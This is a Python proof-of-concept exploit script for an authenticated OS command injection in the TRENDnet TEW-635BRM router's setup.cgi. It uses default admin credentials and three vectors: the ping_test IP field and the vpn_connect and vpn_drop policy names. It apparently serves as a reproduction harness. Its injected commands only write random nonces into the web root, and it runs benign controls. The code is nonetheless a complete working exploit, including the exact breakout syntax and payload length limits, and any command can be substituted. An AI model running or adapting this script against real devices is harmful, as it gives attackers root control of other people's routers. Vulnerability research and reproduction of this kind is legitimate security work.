#!/usr/bin/env python3
"""CVE-2026-151117 -- TRENDnet TEW-635BRM 1.00.1C setup.cgi authenticated
OS command injection, three vectors (CWE-78).

  (a) todo=ping_test   parameter c4_IPAddr
        setup.cgi 0x4089ec:
          sprintf(cmd, "/bin/ping -c 4 %s", c4_IPAddr);
          myPipe(cmd, ...)  -> popen(cmd) in the root CGI process
        A '|' breaks out of the ping command: 127.0.0.1|<cmd>
        (c4_IPAddr must stay under ~118 bytes: the cmd buffer is 132 bytes
        in a 160-byte frame; longer payloads overflow setup.cgi itself.)
        Requires this_file=diag.htm, next_file=diagping.htm.

  (b) todo=vpn_connect parameter policy_name
        setup.cgi COMMAND("/usr/local/lib/ipsec/whack --name %s --initiate",
        policy_name) -> /tmp/cmd_agent FIFO -> cmd_agent_ap (root daemon)
        system(cmd).  policy_name = "x;<cmd>;" breaks out of the command.

  (c) todo=vpn_drop    parameter policy_name
        same relay, COMMAND("... --terminate", policy_name).

EVIDENCE CHANNEL
----------------
Each vector's injected command writes a fresh random nonce into the web root
over HTTP (GET /p151117<x>_<nonce>.txt) and compares it to the nonce.
Controls: before each vector the proof file is 404; a plain
c4_IPAddr=127.0.0.1 ping request and a plain policy_name request create no
files.  HTTP 200 alone is NOT treated as evidence.
"""
import argparse
import base64
import http.client
import os
import re
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"


def req(host, port, method, path, form=None, timeout=40):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    body = urllib.parse.urlencode(form).encode() if form is not None else None
    headers = {"Authorization": hdr}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request(method, path, body=body, headers=headers)
        r = c.getresponse()
        data = r.read()
        st = r.status
        c.close()
        return st, data
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def get(host, port, path, retries=4):
    st, body = 0, b""
    for _ in range(retries):
        st, body = req(host, port, "GET", path)
        if st in (200, 404):
            break
        time.sleep(1)
    return st, body


def post_setup(host, port, form):
    return req(host, port, "POST", "/setup.cgi", form)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    a = ap.parse_args()
    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:80], bool(holds)))
        if not holds:
            ok = False

    def readback(path, nonce):
        got = b""
        for _ in range(6):
            time.sleep(0.5)
            gs, got = get(host, port, path)
            if gs == 200 and got.strip() == nonce.encode():
                return gs, got
        return gs, got

    # -- setup ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control: benign requests create nothing ------------------------------
    cn = os.urandom(8).hex()
    ctl = "/p151117ctl_%s.txt" % cn
    st, _ = get(host, port, ctl)
    check("control", "control proof file absent before", "HTTP %d" % st, st == 404)

    st, _ = post_setup(host, port, {
        "todo": "ping_test", "this_file": "diag.htm", "next_file": "diagping.htm",
        "c4_IPAddr": "127.0.0.1"})
    st2, _ = get(host, port, ctl)
    check("control", "plain ping_test c4_IPAddr=127.0.0.1 creates no proof file",
          "POST HTTP %d, GET HTTP %d" % (st, st2), st2 == 404)

    st, _ = post_setup(host, port, {
        "todo": "vpn_connect", "next_file": "index.htm", "policy_name": "plainpolicy"})
    st2, _ = get(host, port, ctl)
    check("control", "plain vpn_connect policy_name creates no proof file",
          "POST HTTP %d, GET HTTP %d" % (st, st2), st2 == 404)

    # -- vector (a): ping_test c4_IPAddr via '|' ------------------------------
    n1 = os.urandom(8).hex()
    p1 = "/p151117a_%s.txt" % n1
    st, _ = post_setup(host, port, {
        "todo": "ping_test", "this_file": "diag.htm", "next_file": "diagping.htm",
        "c4_IPAddr": "127.0.0.1|/bin/echo %s >/usr/www%s" % (n1, p1)})
    gs, got = readback(p1, n1)
    check("vector-a", "ping_test c4_IPAddr='127.0.0.1|<cmd>': nonce read back over HTTP",
          "POST HTTP %d, GET HTTP %d %r" % (st, gs, got[:40]),
          gs == 200 and got.strip() == n1.encode())

    # -- vector (b): vpn_connect policy_name -> cmd_agent_ap ------------------
    n2 = os.urandom(8).hex()
    p2 = "/p151117b_%s.txt" % n2
    st, _ = post_setup(host, port, {
        "todo": "vpn_connect", "next_file": "index.htm",
        "policy_name": "x;/bin/echo %s >/usr/www%s;" % (n2, p2)})
    gs, got = readback(p2, n2)
    check("vector-b", "vpn_connect policy_name='x;<cmd>;': nonce read back over HTTP",
          "POST HTTP %d, GET HTTP %d %r" % (st, gs, got[:40]),
          gs == 200 and got.strip() == n2.encode())

    # -- vector (c): vpn_drop policy_name -> cmd_agent_ap ---------------------
    n3 = os.urandom(8).hex()
    p3 = "/p151117c_%s.txt" % n3
    st, _ = post_setup(host, port, {
        "todo": "vpn_drop", "next_file": "index.htm",
        "policy_name": "x;/bin/echo %s >/usr/www%s;" % (n3, p3)})
    gs, got = readback(p3, n3)
    check("vector-c", "vpn_drop policy_name='x;<cmd>;': nonce read back over HTTP",
          "POST HTTP %d, GET HTTP %d %r" % (st, gs, got[:40]),
          gs == 200 and got.strip() == n3.encode())

    # -- after ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("after", "web server still serving after all injections",
          "HTTP %d, %d bytes" % (st, len(body)), st == 200)

    print("%-8s %-62s %-82s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 170)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-82s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS authenticated OS command injection executed as root "
              "via 3 vectors (ping_test c4_IPAddr, vpn_connect/vpn_drop policy_name); "
              "random nonces %s/%s/%s read back over HTTP" % (n1, n2, n3))
        return 0
    print("REPRO_VERDICT: FAIL command injection not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
